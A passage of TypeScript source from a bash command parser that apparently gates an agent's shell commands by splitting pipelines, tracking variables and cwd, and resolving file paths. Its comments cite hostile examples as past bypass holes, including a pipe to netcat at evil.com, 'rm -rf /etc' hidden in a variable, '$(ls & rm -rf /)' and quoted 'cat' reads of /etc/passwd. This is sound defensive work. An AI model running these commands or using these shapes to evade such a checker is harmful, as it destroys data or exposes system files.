 * bases for a token whose own segment is unidentifiable, e.g. a command
 * substitution inside a command argument). */
function containmentCandidates(nodeText: string, segments: BashSegment[]): number[] | undefined {
  const t = nodeText.trim();
  if (!t) return undefined;
  const c: number[] = [];
  for (let i = 0; i < segments.length; i++) {
    if (segments[i].text.includes(t)) c.push(i);
  }
  return c.length ? c : undefined;
}

/** Classify an opaque expansion in path position (see OpaqueRef). */
function opaqueRef(node: TSNode, arg: string, cwd: string, segIdx: number, segments: BashSegment[]): OpaqueRef | null {
  const val = flagValue(arg);
  if (!isOpaqueValue(val)) return null;
  const cands = segIdx < 0 ? containmentCandidates(node.text, segments) : undefined;
  const mk = (kind: OpaqueRef["kind"], prefixDir?: string, words?: string[]): OpaqueRef => {
    const r: OpaqueRef = { raw: val, segIdx, kind };
    if (prefixDir) r.prefixDir = prefixDir;
    if (words) r.words = words;
    if (cands) r.candidates = cands;
    return r;
  };
  // Leading form: $var or $var/rest, bound by an enclosing loop.
  const ref = loopBoundRef(val);
  if (ref !== null) {
    const inList = enclosingLoopInList(node, ref.name);
    if (inList !== null) {
      // Base-independent: every in-list word is pinned to a known root
      // (absolute or ~/, realpath/glob-verified) — no base needed at all.
      if (inList.every(w => !isBareName(w) && isAllowedRootToken(w, cwd))) return null;
      // Base-dependent: bare names and cwd-local finds — the values are
      // relative to the runtime cwd; the resolver bounds them against the
      // tracked effective base.
      if (inList.every(w => isBareName(w) || isCwdLocalWord(w))) {
        return mk("cwdLocal");
      }
      // Literal-path in-list (absolute, ~/, or base-relative, no expansion,
      // no glob, no ..): the value is exactly one of the words — concrete
      // locations the resolver can name.
      if (inList.every(isLiteralInListWord)) {
        return mk("loopList", undefined, inList);
      }
      // Relative-glob in-list (*/x.ts, dir/*, mixed bare+glob): every
      // expansion lands under the runtime cwd — bounded like a bare name
      // against the tracked effective base. Checked after loopList so an
      // all-literal in-list keeps its concrete-word precision.
      if (inList.every(isCwdLocalRelWord)) {
        return mk("cwdLocal");
      }
      // Variable-expression in-list (`for x in $f`, `for x in "$a" "$b"`):
      // delegate resolution of each word (plus optional `/rest` tail) to the
      // assignment resolver so `f=$(find . ...); for x in $f` stays cwdLocal.
      if (inList.every(w => {
        const u = w.length >= 2 && w.startsWith('"') && w.endsWith('"') ? w.slice(1, -1) : w;
        return /^\$(?:[A-Za-z_][A-Za-z0-9_]*|\{[A-Za-z_][A-Za-z0-9_]*\})$/.test(u);
      })) {
        const exprWords = inList.map(w => {
          const u = w.length >= 2 && w.startsWith('"') && w.endsWith('"') ? w.slice(1, -1) : w;
          return ref.rest !== null ? `${u}/${ref.rest}` : u;
        });
        return mk("loopExpr", undefined, exprWords);
      }
      // Mixed (bare + root-pinned) or expanded in-list — the value set spans
      // bases — opaque (the resolver may still bind a prefixed form below).
    } else if (enclosingWhileReadCwdLocal(node, ref.name)) {
      return mk("cwdLocal");
    }
  }
  // Trailing form: static prefix + loop-bound reference (+ expansion-free
  // tail) — pinned.
  const trail = trailingLoopRef(val);
  if (trail !== null) {
    const inList = enclosingLoopInList(node, trail.name);
    if (inList !== null && inList.every(isBoundedInListWord)) {
      const prefixDir = resolvePinPrefix(trail.prefix, cwd);
      if (prefixDir) return mk("pinned", prefixDir);
    }
  }
  // Embedded form: exactly one loop-bound reference inside an expansion-free
  // name (`examiner_report_$y.txt`, `logs/$y-2019.log`) — an all-literal
  // in-list makes every expansion a concrete substituted word (resolved
  // against the tracked base like loopList).
  const emb = embeddedLoopRef(val);
  if (emb !== null) {
    const inList = enclosingLoopInList(node, emb.name);
    if (inList !== null) {
      if (inList.every(isLiteralInListWord)) {
        return mk("loopList", undefined,
          inList.map(w => emb.before + (dequoteInListWord(w) ?? w) + emb.after));
      }
      // cwd-local in-list over a relative static part (`for d in */; do cat
      // "${d}CHANGELOG.md"`): before + word + after stays under the runtime
      // cwd. Only the leading form carried this classification, so the
      // 2026-10-04 ledger token fell to "opaque" — a sentinel that can never
      // converge. An absolute static part is NOT cwd-local (fail closed: the
      // token lands wherever the prefix points, which this branch cannot
      // prove); the trailing form already covers the provable pinned shape.
      if (!emb.before.startsWith("/") && !emb.before.startsWith("~") &&
          inList.every(w => isBareName(w) || isCwdLocalRelWord(w))) {
        return mk("cwdLocal");
      }
    }
  }
  return mk("opaque");
}

/** Check if a token looks like a filesystem path worth resolving. */
function isPathCandidate(token: string, hasExpansion = true): boolean {
  if (!token) return false;
  if (hasExpansion && HOME_TOKEN_RE.test(token)) return true; // $HOME/… / ${HOME}/… — expanded below
  if (URL_PATTERN.test(token)) return false; // URL

  // For flag values like --file=/etc/passwd or -f=/etc/passwd,
  // extract the value after = and check if that is a path.
  // Plain flags without = are never paths.
  if (token.startsWith("-")) {
    const eqIdx = token.indexOf("=");
    if (eqIdx === -1 || eqIdx >= token.length - 1) return false;
    token = token.slice(eqIdx + 1);
    if (!token) return false;
    // Fall through to path checks below
  } else {
    // Env assignment (FOO=/bar) — skip
    const eqIdx = token.indexOf("=");
    const slashIdx = token.indexOf("/");
    if (eqIdx !== -1 && (slashIdx === -1 || eqIdx < slashIdx)) return false;

    // @scope/package patterns
    if (token.startsWith("@") && !token.startsWith("@/")) return false;
  }

  // Bare slashes (// JS comments, lone /)
  if (BARE_SLASH_RE.test(token)) return false;

  // Must look like a path. `~` covers every tilde-expansion form (bare `~`,
  // `~/…`, `~user`, `~user/…` — expandTilde resolves each; a QUOTED `"~"`
  // is a literal filename and arrives quoted, so it is not a candidate).
  return (
    token.startsWith("/") ||
    token.startsWith("./") ||
    token.startsWith("~") ||
    token.includes("..")
  );
}

// ── Command name extraction ────────────────────────────────────────────────

/** The node standing in argv0 (the walk getCommandName uses, as a node). */
function commandNameNode(node: TSNode): TSNode | null {
  if (node.type !== "command") return null;
  for (let i = 0; i < node.childCount; i++) {
    const child = node.child(i);
    if (!child) continue;
    // command_name may contain multiple children (e.g., "npm" "run"): the
    // first word is the name.
    if (child.type === "command_name") return child.childCount > 0 ? child.child(0) : null;
    if (WORD_TYPES.has(child.type)) return child;
  }
  return null;
}

/** The same word, NOT case-folded: getCommandName's result is a lookup key for a
 *  closed set, but G4's mint treats argv0 as a FILESYSTEM PATH, and a path
 *  resolves by case (`/tmp/Evil/git` is not `/tmp/evil/git`). */
function getCommandNameWord(node: TSNode): string | null {
  const n = commandNameNode(node);
  if (!n) return null;
  return resolveNodeText(n);
}

/** Get the command name from a command AST node. */
function getCommandName(node: TSNode): string | null {
  const n = commandNameNode(node);
  if (!n) return null;
  // The shell value of the word, never the raw node text: `"cat"`, `$'cat'`
  // and `\cat` all run cat, and a raw read made them unknown programs — not
  // path-aware, so `"cat" /etc/passwd` minted no operand and the read bar
  // never saw the file (3.50.0).
  return resolveNodeText(n).toLowerCase();
}

/** An assignment value that is not a statically known program name. */
const NON_LITERAL_VALUE_RE = /[$`{}*?[\]\\]/;

/**
 * The program name an opaque argv0 stands for, when the command's own text
 * proves it: the variable is assigned exactly ONCE in the scope visible to
 * this segment (the same visibility var-resolution uses — a ( ) subshell sees
 * only pre-fork assignments), and the value carries no expansion or glob.
 * The WHOLE value is returned, because bash word-splits an unquoted `$C`:
 * `C="rm -rf /etc"; $C` hands the shell argv [rm, -rf, /etc] — the first word
 * is the program, the rest are its arguments (see the caller's splice). With a
 * quoted `"$C"` there is no split, so the whole (trimmed) value IS the argv —
 * a multi-word single argv is no program on the closed set, which lands in the
 * caller's unknown-program rule rather than a guess.
 * Anything else — unset, reassigned, `C=$(…)`, `C="x $y"`, glued `$DIR/bin`,
 * `${C:-cat}` — → null: the caller's unknown-program rule applies rather than
 * a guess. (The same assigned-exactly-once + literal invariants the opaque-REF
 * resolver documents.)
 */
function provableArgv0Name(
  nameNode: TSNode,
  segments: BashSegment[],
  assignments: ShellAssignment[],
  segIdx: number,
): string | null {
  const m = resolveNodeText(nameNode).trim().match(/^\$\{?([A-Za-z_][A-Za-z0-9_]*)\}?$/);
  if (!m || segIdx < 0 || segIdx >= segments.length) return null;
  // The resolver's own visibility rules (scope chain, last write wins, a
  // write that may not run is only a candidate): anything but ONE value means
  // the program name is not provable.
  const values = visibleAssignments(segments, segIdx, assignments).get(m[1]);
  if (!values || values.length !== 1) return null;
  let v = values[0].trim();
  const q = v.match(/^(['"])(.*)\1$/s);
  if (q) v = q[2];
  if (!v || NON_LITERAL_VALUE_RE.test(v)) return null;
  return v;
}

/** Collect all command nodes from the AST. */
function collectCommandNodes(node: TSNode): TSNode[] {
  if (SKIP_TYPES.has(node.type)) return [];
  if (node.type === "command") return [node];

  const results: TSNode[] = [];
  for (let i = 0; i < node.childCount; i++) {
    const child = node.child(i);
    if (child) results.push(...collectCommandNodes(child));
  }
  return results;
}

// ── Segment extraction ──────────────────────────────────────────────────────

/**
 * Segment of a bash command, split on &&, ||, ;, |, |&, &.
 * Each segment represents one logical command or pipeline.
 */
export interface BashSegment {
  /** Raw text of the segment. */
  text: string;
  /** Operators present within the segment (e.g. "|", ">", "2>"). */
  ops: string[];
  /**
   * The pipeline stages of this segment, as the AST saw them (G1).
   *
   * A pipeline is ONE segment (its stages share a cwd and a stdin chain) but
   * every rule that decides what the segment RUNS must decide it per stage:
   * the signature of stage 0 used to speak for the whole pipe — `ls | nc
   * evil.com 4444` was signed "ls", `cd /etc && true | cat passwd` never saw
   * the base its second stage read. Consumers used to re-split the text with
   * `splitOnPipe` (and `segment-analysis.ts` hand-built a pseudo-segment per
   * stage, which is how the 2026-08-24 `ls | bash /any/script` hole got
   * patched); a parser-built list keeps one authority for what a stage is.
   *
   * Absent (or one entry) = the segment is a single command. A stage may
   * itself be a compound (`(cd x && y) | grep` folds the LAST inner segment);
   * list operators inside a stage are handled by `splitIntoSegments`.
   * Use `segmentStages(seg)` — it falls back to a quote-aware text split for
   * hand-built segments (delegation tails, tmux payloads).
   */
  stages?: string[];
  /** Whether this segment contains subshell constructs ($(), ``). */
  hasSubshell: boolean;
  /** Inner command texts of subshell $() and process >() substitutions (empty if none). */
  subshellTexts?: string[];
  /** Operator preceding this segment in the flat list ("&&", "||", ";", "&"). */
  precedingOp?: string;
  /**
   * Code this segment hands to an interpreter (an inline `-c`/`-e` program, a
   * heredoc body), as the parser saw it. `baseWriteAccess` decides write-ness
   * from that evidence instead of from the shape of the call — an interpreter
   * whose inspected body writes nothing does not write the base it runs in.
   * Absent means the caller has no body text: not inspectable, write-capable.
   */
  codeBodies?: CodeBody[];
  /** Segment runs in a background subshell (its cd does not persist into later segments). */
  backgrounded?: boolean;
  /**
   * Segment runs in a conditional branch body (if/elif/else then, case item).
   * Its execution is branch-dependent: a cd here may or may not have run. Two
   * distinct branch-cd targets make the post-compound base unresolvable —
   * trackEffectiveCwd freezes ("last one wins" would under-flag the other
   * branch's runtime cwd, e.g. `case $z in a) cd /etc;; b) cd /tmp;; esac; cat x`).
   */
  conditionalBranch?: boolean;
  /** Direct enclosing `do_group` node id (for same-iteration var resolution). */
  loopBlockId?: number;
  /**
   * Depth of enclosing `( )` subshell nodes (0 = top level). A subshell runs
   * in a child process: a cd inside it sets only the subshell's local base,
   * never the outer one. trackEffectiveCwd scopes its base stack by this
   * depth so inner cds don't leak into (or poison) the outer base.
   */
  subshellDepth?: number;
  /**
   * Chain of enclosing `( )` subshell node ids, outermost first (absent at
   * top level). The scope identity the resolver needs: `at` alone cannot tell
   * `( V=a ); ( cat $V )` apart from `( V=a; cat $V )`, and merging them let a
   * write in one subshell answer a reference in its sibling (4.5.0).
   */
  scope?: number[];
  /**
   * For a `cd $var` whose target is the variable of an enclosing for loop:
   * the loop's in-list words. resolveCdTarget uses them to thread a known
   * local base (single-candidate) instead of freezing to unknown.
   */
  loopCdInList?: string[];
}

/** Node types that are shell operators (split points or internal ops). */
/** List operators that CONTINUE the current and-or chain into the next
 *  segment ("&&", "||", "|", "|&", "&" — see splitOnOp). */
const CHAIN_OPS = new Set(["&&", "||", "|", "|&", "&"]);
/** Children that START a fresh and-or chain: the ";" list separator, the
 *  case-item boundaries (")", ";;"), and compound keywords — body/clause
 *  starts (do/then/else/elif/…) and heads (if/for/while/…/in/case), all of
 *  which precede the next segment's own list. A chain-start segment is
 *  tagged precedingOp ";" (statement anchor for cd threading). */
const CHAIN_STARTS = new Set([
  ";", ")", ";;",
  "for", "while", "until", "if", "elif", "else", "in", "do", "then", "case",
  "fi", "done", "esac", "{", "}",
]);
/** Statement positions in a container: may emit segments (or, like
 *  test_command, may not) and always separate and-or chains — two adjacent
 *  statement siblings with no operator between them are newline-separated,
 *  which tree-sitter emits with NO operator node (an implicit ";"). */
const STATEMENT_ITEMS = new Set([
  "command", "test_command", "list", "pipeline", "subshell",
  "redirected_statement", "variable_assignment", "declaration_command",
  "for_statement", "while_statement", "until_statement", "if_statement",
  "case_statement", "do_group", "case_item", "else_clause", "elif_clause",
  "compound_statement",
]);

/** Nodes that hold statements in their own children (the containers the
 *  segment walker descends statement-by-statement), plus `subshell`, whose
 *  statements are DIRECT children (measured: `( V=x )` has no `list`).
 *  A `variable_assignment` in one of these slots is a real write to the
 *  shell variable — at ANY nesting depth (4.5.0: only the top level was
 *  recorded, so a `( V=/etc; cat $V )` write was invisible and the resolver
 *  answered the reference with a stale outer value). */
const STMT_CONTAINERS = new Set([
  "program", "list", "subshell", "compound_statement", "do_group",
  "if_statement", "elif_clause", "else_clause", "case_item",
  "for_statement", "while_statement", "until_statement",
]);
/** Containers whose statements may not run at all — a branch body, a loop
 *  body, or a loop HEAD (`while V=$(f); do …`). A write there is only one
 *  possible value of the name, never the value (see ShellAssignment.mayNotRun). */
const MAY_NOT_RUN_CONTAINERS = new Set([
  "do_group", "if_statement", "elif_clause", "else_clause", "case_item",
  "for_statement", "while_statement", "until_statement",
]);

/**
 * Recursively walk the AST to extract segments.
 * - binary_expression (&&, ||) → split into separate segments
 * - command_list (;) → split into separate segments
 * - pipeline (|, |&) → group as one segment with pipe ops
 * - backgrounding (&) → split into separate segments
 * - command/file_redirect → leaf segment
 *
 * Side effects (document order, same walk that emits the segments):
 *  - `assignments` — top-level standalone assignments (`f=x`), with `at` =
 *    the segment count at the assignment's position (its visibility bound for
 *    var-resolution). Env-prefix and subshell-local assignments never reach
 *    the intercept (they are command children / inside a subshell node).
 *  - `segMap` — node id → segment index, so parseCommand can tell which
 *    segment an opaque token belongs to (var-resolution resolves it against
 *    that segment's visible assignments and effective cwd).
 */
function extractSegmentsFromNode(
  node: TSNode,
  assignments: ShellAssignment[],
  segMap: Map<number, number>,
): BashSegment[] {
  const segments: BashSegment[] = [];

  // Document-order slot: the boundary seen so far belongs to the NEXT
  // segment pushed (boundaries and segments strictly interleave in walk
  // order; a segment push always consumes the slot). Two kinds:
  // - pendingOp — a CHAIN_OPS operator: the segment continues its chain.
  // - chainStart — the segment starts a FRESH and-or chain (command start,
  //   ";", a compound body start, a case-item body, a subshell fork, or an
  //   implicit ";" between newline-separated siblings). It is tagged
  //   precedingOp ";" so trackEffectiveCwd refreshes its statement anchor.
  // A "||" must not clobber a pending chain start: a segmentless statement
  // (test_command) between the boundary and the first segment cannot have
  // changed the cwd, so the anchor (the base now) IS the chain's start base.
  let pendingOp: string | null = null;
  let chainStart = false;
  // Depth of enclosing `( )` subshells during the walk (see BashSegment.subshellDepth).
  let subshellDepth = 0;
  // Chain of enclosing `( )` subshell NODE IDS, outermost first (4.5.0, see
  // ShellAssignment.scope / BashSegment.scope). Identity, not depth: the two
  // subshells in `( V=a ); ( cat $V )` sit at the same depth and must not
  // merge into one scope — only an ancestor scope feeds a reference.
  const scopeStack: number[] = [];
  const loopBlockStack: number[] = [];
  // Depth of enclosing conditional branch bodies (see BashSegment.conditionalBranch).
  let branchDepth = 0;
  // Depth of enclosing function bodies. A body runs only when the function is
  // called (and `local` rebinds names inside it), so a write there is never
  // the value a later reference reads — candidate at best (see mayNotRun).
  let fnDepth = 0;
  const pushSeg = (seg: BashSegment): void => {
    if (chainStart) seg.precedingOp = ";";
    else if (pendingOp) seg.precedingOp = pendingOp;
    pendingOp = null;
    chainStart = false;
    if (branchDepth > 0) seg.conditionalBranch = true;
    if (subshellDepth > 0) seg.subshellDepth = subshellDepth;
    if (scopeStack.length > 0) seg.scope = [...scopeStack];
    if (loopBlockStack.length > 0 && branchDepth === 0) seg.loopBlockId = loopBlockStack[loopBlockStack.length - 1];
    segments.push(seg);
  };

  // ── Type handlers ──

  type Handler = (n: TSNode) => void;

  /** Recurse into all children (default handler). */
  const recurseAll: Handler = (n) => {
    for (let i = 0; i < n.childCount; i++) {
      const child = n.child(i);
      if (child) walk(child);
    }
  };

  /**
   * Statement container: process children in document order, maintaining
   * the op/boundary slot for the next segment. Handles program, list, and
   * the compound-body containers — in tree-sitter-bash 0.25 the ;-separated
   * statements inside for/if/while/case/{} bodies sit DIRECTLY under the
   * container node (not under a `list`), and newline separators emit no
   * operator node at all (two adjacent statement siblings imply a ";").
   * An `&` backgrounds its PRECEDING sibling (which runs in a subshell) —
   * mark those segments retroactively.
   */
  const splitOnOp: Handler = (n) => {
    // Absolute index into the shared segments array where the current
    // and-or list began (for `&` marking). Initialized to the array length
    // at container entry — a nested body's `&` must never reach back past
    // this container's boundary — and advanced at EVERY chain-start
    // boundary (`;`, keywords, implicit newline `;`): the list an `&`
    // backgrounds is the one that began after the last such boundary.
    let prevStart = segments.length;
    let prevWasStatement = false;
    // Conditional branch bodies (then/else/case-item) — segments inside are
    // tagged conditionalBranch. A body opens at `then` / `else` / `)` and
    // closes at `fi` / `esac` / `;;`, at an else/elif clause sibling (which
    // starts its own region), or at the end of the children.
    let branchSave: number | null = null;
    const endBranch = (): void => {
      if (branchSave !== null) { branchDepth = branchSave; branchSave = null; }
    };
    for (let i = 0; i < n.childCount; i++) {
      const child = n.child(i);
      if (!child) continue;
      const t = child.type;
      if (CHAIN_OPS.has(t)) {
        if (t === "&" && segments.length > prevStart) {
          for (let j = prevStart; j < segments.length; j++) segments[j].backgrounded = true;
        }
        pendingOp = t; // "&&" | "||" | "|" | "|&" | "&" — precedes the next segment
        prevStart = segments.length;
        prevWasStatement = false;
        continue;
      }
      if (t === "then" || t === "else" || (t === ")" && n.type === "case_item")) {
        if (branchSave === null) branchSave = branchDepth;
        branchDepth++;
        chainStart = true;
        prevStart = segments.length;
        prevWasStatement = false;
        continue;
      }
      if (CHAIN_STARTS.has(t)) {
        chainStart = true;
        if (t === "fi" || t === "esac" || t === ";;") endBranch();
        prevStart = segments.length;
        prevWasStatement = false;
        continue;
      }
      if (STATEMENT_ITEMS.has(t)) {
        if (t === "else_clause" || t === "elif_clause") endBranch(); // the then-body is over
        if (prevWasStatement) { chainStart = true; prevStart = segments.length; } // implicit ";" between sibling statements
        walk(child);
        prevWasStatement = true;
        continue;
      }
      // keyword/word leaf (for-head, in-list words, test operators, …) —
      // cannot carry or consume a boundary
      walk(child);
      prevWasStatement = false;
    }
    endBranch();
  };

  /** Group pipeline commands into one segment with pipe ops. */
  const handlePipeline: Handler = (n) => {
    const cmdTexts: string[] = [];
    const ops = new Set<string>();
    let segHasSubshell = false;
    for (let i = 0; i < n.childCount; i++) {
      const child = n.child(i);
      if (!child) continue;
      if (child.type === "|" || child.type === "|&") {
        ops.add(child.type);
      } else if (child.type === "command") {
        cmdTexts.push(child.text.trim());
        if (nodeHasSubshell(child)) segHasSubshell = true;
      } else {
        // redirected_statement, subshell, etc. — recurse to extract commands.
        // A compound child can produce multiple segments split on && / ; / & (e.g. a
        // redirected_statement wrapping "A && B", or a subshell). Only the LAST
        // newly-added segment is the pipeline stage feeding the next `|`; earlier
        // segments are separate commands (control operators) and must remain
        // top-level segments. Folding them in would hide them behind the last
        // stage's signature — e.g. "cd … && npx vitest 2>&1 | grep" collapsing to
        // a single "cd"-signed segment and auto-allowing the hidden npx.
        // (prevCount guard avoids stealing pre-existing segments — the bug that
        // the prior "merge all" loop was band-aiding.)
        const prevCount = segments.length;
        walk(child);
        if (segments.length > prevCount) {
          const last = segments.pop()!;
          cmdTexts.push(last.text);
          segHasSubshell = segHasSubshell || last.hasSubshell;
          for (const op of last.ops) ops.add(op);
        }
      }
    }
    if (cmdTexts.length > 0) {
      pushSeg({
        text: cmdTexts.join(" | "),
        ops: [...ops],
        hasSubshell: segHasSubshell,
        subshellTexts: extractSubshellInnerTexts(n),
        // G1: the stages of the pipe, verbatim from the AST children (the
        // `text` above is a reconstruction — it normalizes "|&" to " | ").
        // Only the folded compound can carry list operators inside a stage.
        // Empty stage texts are dropped: `() | cat` runs one command, and an
        // empty stage would read as an unapproved one (the text split used to
        // drop it — same behavior, one authority).
        stages: (() => {
          const kept = cmdTexts.filter((t) => t.trim() !== "");
          return kept.length > 1 ? kept : undefined;
        })(),
      });
      const idx = segments.length - 1;
      for (let i = 0; i < n.childCount; i++) {
        const child = n.child(i);
        if (child && child.type === "command") segMap.set(child.id, idx);
      }
      // Compound children (folded redirected_statements) recorded their inner
      // commands during the walk — the pop+push above keeps their index valid.
    }
  };

  /** Group command + its redirects as one segment. */
  const handleRedirectedStatement: Handler = (n) => {
    let hasCompoundChild = false;
    const cmdTexts: string[] = [];
    const redirectTexts: string[] = [];
    const ops = new Set<string>();
    let segHasSubshell = false;
    for (let i = 0; i < n.childCount; i++) {
      const child = n.child(i);
      if (!child) continue;
      if (child.type === "command") {
        cmdTexts.push(child.text.trim());
        if (nodeHasSubshell(child)) segHasSubshell = true;
      } else if (child.type === "file_redirect") {
        const redirText = child.text.trim();
        cmdTexts.push(redirText);
        redirectTexts.push(redirText);
        const redirectOps = detectOpsInNode(child);
        for (const op of redirectOps) ops.add(op);
      } else if (child.type === "heredoc_redirect") {
        // For heredoc, only include the operator + delimiter (e.g. "<< 'PYEOF'"), not the body.
        // The body is opaque data/code that the parser skips — including it would cause
        // dangerousContextPatterns to match content that isn't actually shell commands.
        const heredocParts: string[] = [];
        for (let j = 0; j < child.childCount; j++) {
          const gc = child.child(j);
          if (!gc) continue;
          if (gc.type === "<<" || gc.type === "<<<" || gc.type === "heredoc_start") {
            heredocParts.push(gc.text);
          }
          // Skip heredoc_body and heredoc_end — they are opaque to shell analysis
        }
        const heredocShort = heredocParts.join(" ").trim();
        if (heredocShort) {
          cmdTexts.push(heredocShort);
          redirectTexts.push(heredocShort);
        }
        const redirectOps = detectOpsInNode(child);
        for (const op of redirectOps) ops.add(op);
      } else {
        // list, binary_expression, pipeline, for_statement, while_statement, if_statement, etc.
        hasCompoundChild = true;
        walk(child);
      }
    }
    if (!hasCompoundChild && cmdTexts.length > 0) {
      pushSeg({ text: cmdTexts.join(" "), ops: [...ops], hasSubshell: segHasSubshell, subshellTexts: extractSubshellInnerTexts(n) });
      const idx = segments.length - 1;
      for (let i = 0; i < n.childCount; i++) {
        const child = n.child(i);
        if (child && (child.type === "command" || child.type === "file_redirect")) segMap.set(child.id, idx);
      }
    } else if (hasCompoundChild && redirectTexts.length > 0) {
      if (segments.length > 0) {
        // Propagate redirects to the last segment so hasWriteRedirect can detect them
        segments[segments.length - 1].text += " " + redirectTexts.join(" ");
        for (const op of ops) segments[segments.length - 1].ops.push(op);
        const idx = segments.length - 1;
        for (let i = 0; i < n.childCount; i++) {
          const child = n.child(i);
          if (child && child.type === "file_redirect") segMap.set(child.id, idx);
        }
      } else {
        // Compound child walk produced no segments (e.g. empty subshell "() > out").
        // Create a redirect-only segment so write-redirect detection isn't silently lost.
        pushSeg({ text: redirectTexts.join(" "), ops: [...ops], hasSubshell: false, subshellTexts: extractSubshellInnerTexts(n) });
        const idx = segments.length - 1;
        for (let i = 0; i < n.childCount; i++) {
          const child = n.child(i);
          if (child && child.type === "file_redirect") segMap.set(child.id, idx);
        }
      }
    }
  };

  /** Leaf: single command or redirect. */
  const handleLeaf: Handler = (n) => {
    const ops = detectOpsInNode(n);
    const seg: BashSegment = { text: n.text.trim(), ops, hasSubshell: nodeHasSubshell(n), subshellTexts: extractSubshellInnerTexts(n) };
    if (n.type === "command") {
      const inList = extractLoopCdBinding(n);
      if (inList) seg.loopCdInList = inList;
    }
    pushSeg(seg);
    segMap.set(n.id, segments.length - 1);
  };



  // ── Handler map ──

  const handlers: Map<string, Handler> = new Map([
    ["program", splitOnOp],
    ["list", splitOnOp],
    ["do_group", (n) => {
      loopBlockStack.push(n.id);
      splitOnOp(n);
      loopBlockStack.pop();
    }],
    ["else_clause", splitOnOp],
    ["elif_clause", splitOnOp],
    ["compound_statement", splitOnOp],
    ["for_statement", splitOnOp],
    ["while_statement", splitOnOp],
    ["until_statement", splitOnOp],
    ["if_statement", splitOnOp],
    ["case_statement", splitOnOp],
    ["case_item", splitOnOp],
    ["pipeline", handlePipeline],
    ["redirected_statement", handleRedirectedStatement],
    ["command", handleLeaf],
    ["file_redirect", handleLeaf],
  ]);

  // ── Walk ──

  function walk(n: TSNode): void {
    if (SKIP_TYPES.has(n.type)) return;

    if (n.type === "function_definition") {
      fnDepth++;
      recurseAll(n);
      fnDepth--;
      return;
    }

    // `( )` subshell: runs in a child process — every segment inside carries
    // the extra depth so cd threading stays scoped to the subshell.
    if (n.type === "subshell") {
      subshellDepth++;
      scopeStack.push(n.id);
      // The subshell's list starts a fresh chain at the fork point.
      const outer = chainStart;
      chainStart = true;
      recurseAll(n);
      chainStart = outer;
      scopeStack.pop();
      subshellDepth--;
      return;
    }

    // Statement assignment: not a segment, but data for the variable resolver
    // (f=x; cat $f) and for cd threading. Qualifies in statement position — any
    // container the walker descends (4.5.0), NOT only the top level: an
    // invisible write is worse than no write, because the resolver then answers
    // the reference with a stale outer value and allows a path the command never
    // reads (`V=$HOME/x; ( V=/etc; cat $V/passwd )` allowed ~/x/passwd). An env
    // prefix (`V=x cmd`, a `command` child) is not a shell write and stays
    // unrecorded, and neither is a backgrounded one (`f=a &` sets nothing here).
    if (n.type === "variable_assignment") {
      // Statement container + the slot node that occupies the
      // statement slot (the assignment itself, or its declaration_command
      // wrapper for `export f=x`).
      const p = n.parent;
      let stmtParent: TSNode | null = null;
      let slot: TSNode = n;
      if (p && STMT_CONTAINERS.has(p.type)) {
        stmtParent = p;
      } else if (p && p.type === "declaration_command") {
        slot = p;
        const gp = p.parent;
        if (gp && STMT_CONTAINERS.has(gp.type)) stmtParent = gp;
      }
      if (stmtParent) {
        for (let i = 0; i < stmtParent.childCount; i++) {
          if (stmtParent.child(i)?.id !== slot.id) continue;
          if (stmtParent.child(i + 1)?.type !== "&") {
            const m = n.text.match(/^([A-Za-z_][A-Za-z0-9_]*)=(.*)$/s);
            if (m) {
              const isCondOp = stmtParent.child(i - 1)?.type === "&&" || stmtParent.child(i - 1)?.type === "||";
              assignments.push({
                name: m[1], value: m[2], at: segments.length,
                scope: [...scopeStack],
                ...(fnDepth > 0 || MAY_NOT_RUN_CONTAINERS.has(stmtParent.type) || isCondOp
                  ? { mayNotRun: true }
                  : {}),
                ...(stmtParent.type === "do_group" && !isCondOp && fnDepth === 0 && branchDepth === 0
                  ? { loopBlockId: stmtParent.id }
                  : {}),
              });
            }
          }
          break;
        }
      }
      // Descend anyway: the value may embed a command substitution whose
      // inner commands become segments (D10: out=$(npx …) is gated like a
      // top-level run form).
      recurseAll(n);
      return;
    }

    const handler = handlers.get(n.type);
    if (handler) {
      handler(n);
      return;
    }

    // default: recurse
    recurseAll(n);
  }

  walk(node);
  return segments;
}

/** Per-parse-session cache for nodeHasSubshell to avoid redundant subtree walks. */
let subshellCache: WeakMap<TSNode, boolean> | null = null;

/** Check if an AST node subtree contains subshell constructs (cached per parse session). */
function nodeHasSubshell(node: TSNode): boolean {
  if (subshellCache?.has(node)) return subshellCache.get(node)!;

  const result =
    node.type === "command_substitution" ||
    node.type === "process_substitution" ||
    [...Array(node.childCount)].some((_, i) => {
      const child = node.child(i);
      return child && nodeHasSubshell(child);
    });

  subshellCache?.set(node, result);
  return result;
}

/**
 * The verbatim body between a substitution's delimiters — $(…), `…`, <(…),
 * >(). Taken from the node's own source span, because the body's grammar
 * shape varies with its operators: `&&`/`||`/`|` bodies arrive as one `list`/
 * `pipeline` child, while `;`- and `&`-separated bodies arrive as SEPARATE
 * children of the substitution node (no wrapper). Child-walking therefore
 * truncated `$(ls & rm -rf /)` to `ls` — everything after the separator was
 * invisible to every consumer of this list. An unrecognized node shape hands
 * over the node text itself, so the body parses as a substitution in command
 * position and is refused (fail closed).
 */
function substitutionBodyText(n: TSNode): string {
  const t = n.text.trim();
  for (const open of ["$(", "<(", ">("]) {
    if (t.startsWith(open) && t.endsWith(")")) return t.slice(open.length, -1);
  }
  if (t.startsWith("`") && t.endsWith("`")) return t.slice(1, -1);
  return t;
}

/**
 * Extract inner command texts from all $() and `cmd` command substitutions,
 * and >()/ <() process substitutions in the subtree. Returns an empty array
 * if none are found. Nested substitutions also appear as their own entries —
 * a body is reported whole AND its inner substitutions are reported
 * individually, so a consumer that classifies bodies one level at a time
 * still sees every program the shell will run.
 */
function extractSubshellInnerTexts(node: TSNode): string[] {
  const texts: string[] = [];
  function walk(n: TSNode): void {
    if (n.type === "command_substitution" || n.type === "process_substitution") {
      const inner = substitutionBodyText(n).trim();
      if (inner) texts.push(inner);
    }
    for (let i = 0; i < n.childCount; i++) {
      const child = n.child(i);
      if (child) walk(child);
    }
  }
  walk(node);
  return texts;
}

/**
 * Check if an argument to `sed` looks like a pattern expression
 * (address, range, or substitution) rather than a file path.
 *
 * Sed patterns start with a delimiter (typically `/`) and have:
 * - A matching closing delimiter
 * - Optionally followed by a single-letter command (p, d, q, w, etc.)
 * - Or a range expression: /pat1/,/pat2/action
 *
 * Real file paths have multi-character directory/file segments.
 */
function isSedPatternArg(arg: string): boolean {
  // Sed substitution: s/pattern/replacement/flags
  if (arg.startsWith("s") && arg.length > 2 && arg[1] !== "/" && !arg[1].match(/[a-zA-Z0-9]/)) {
    return true;
  }

  if (!arg.startsWith("/")) return false;

